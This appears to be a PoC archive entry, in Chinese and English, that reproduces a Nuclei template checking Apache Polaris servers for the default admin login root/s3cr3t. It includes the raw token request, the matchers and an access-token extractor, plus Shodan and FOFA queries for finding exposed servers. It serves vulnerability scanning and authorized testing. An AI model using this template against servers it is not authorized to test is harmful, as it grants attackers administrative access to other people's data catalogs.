---
title: 'apache-polaris-default-login: Apache Polaris - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Polaris
published: '2026-03-25'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-polaris-default-login.yaml
biupoc_url: https://poc.biu.life/ti/e6nD4EPUb3mfTCD_eefvcpUgK_Xpg1h216drhB2OLlNJdaYRVEkbP4qaPVTT1A8qXfq3KJDivMvAEbvNTN1V3RzqIle_Yw
references:
- https://github.com/projectdiscovery/nuclei-templates/pull/15629
- https://pentest-tools.com/vulnerabilities-exploits/apache-polaris-default-login_29039
- https://s4e.io/tools/apache-polaris-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache-polaris-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.1
- https://github.com/apache/polaris
- https://polaris.apache.org/
---

# apache-polaris-default-login: Apache Polaris - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/e6nD4EPUb3mfTCD_eefvcpUgK_Xpg1h216drhB2OLlNJdaYRVEkbP4qaPVTT1A8qXfq3KJDivMvAEbvNTN1V3RzqIle_Yw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Polaris
- **收录日期**：2026-03-25
- **PoC 状态**：Public

## 描述

The Apache Polaris server is configured with default administrative credentials, allowing an attacker to perform unauthorized operations. This template verifies the use of the default username root and password s3cr3t.

## PoC

```yaml
id: apache-polaris-default-login

info:
  name: Apache Polaris - Default Login
  author: icarot
  severity: high
  description: |
    The Apache Polaris server is configured with default administrative credentials, allowing an attacker to perform unauthorized operations. This template verifies the use of the default username root and password s3cr3t.
  reference:
    - https://github.com/apache/polaris
  classification:
    cpe: cpe:2.3:a:apache:polaris:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: apache
    product: polaris
    shodan-query: http.title:"Apache Polaris"
    fofa-query: title="Apache Polaris"
  tags: apache,polaris,default-login,vuln

http:
  - raw:
      - |
        POST /api/catalog/v1/oauth/tokens HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        grant_type=client_credentials&client_id={{username}}&client_secret={{password}}&scope=PRINCIPAL_ROLE:ALL

    attack: pitchfork
    payloads:
      username:
        - root
      password:
        - s3cr3t

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "access_token", "token_type", "issued_token_type", "expires_in")'
        condition: and

    extractors:
      - type: json
        name: accessToken
        json:
          - '.access_token'
# digest: 4a0a004730450220561667f8031810eb6ff6a76b8c97493e89816047afc6235266fa5751f247991c022100d55252cdd049854de1a5464706187e2723edc9131b6c79500eddfaf56b03fc12:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_apache-polaris-default-login-apache-polaris-default-login.yaml`](../../pocs/2026/2026_apache-polaris-default-login-apache-polaris-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-polaris-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/pull/15629
- https://pentest-tools.com/vulnerabilities-exploits/apache-polaris-default-login_29039
- https://s4e.io/tools/apache-polaris-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache-polaris-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.1
- https://github.com/apache/polaris
- https://polaris.apache.org/
